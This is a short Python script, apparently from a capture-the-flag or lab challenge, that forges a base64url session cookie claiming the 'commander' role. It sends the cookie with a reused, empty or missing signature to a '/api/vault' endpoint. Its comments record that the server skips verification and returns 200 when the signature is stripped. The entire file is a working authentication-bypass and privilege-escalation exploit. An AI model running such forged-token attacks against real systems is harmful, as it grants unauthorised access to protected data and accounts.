import requests

BASE = "https://770a4dcb7d30.unit7000.site"
# {"user":"commander","role":"commander"} base64url, no padding:
forged = "eyJ1c2VyIjoiY29tbWFuZGVyIiwicm9sZSI6ImNvbW1hbmRlciJ9"
oldsig = "k-qQznDJ_4jo8WsarZGCceMWxULB8hYomD9sF-kph9k"      # recruit sig (wrong for forged payload)

variants = {
    "forged + reused sig": f"{forged}.{oldsig}",  # server verifies -> 401
    "forged + empty sig":  f"{forged}.",          # server skips verify -> 200
    "forged + no dot":     f"{forged}",           # server skips verify -> 200
}
for name, val in variants.items():
    r = requests.get(f"{BASE}/api/vault", cookies={"session": val})
    print(f"[{r.status_code}] {name:22} -> {r.text[:200]}")
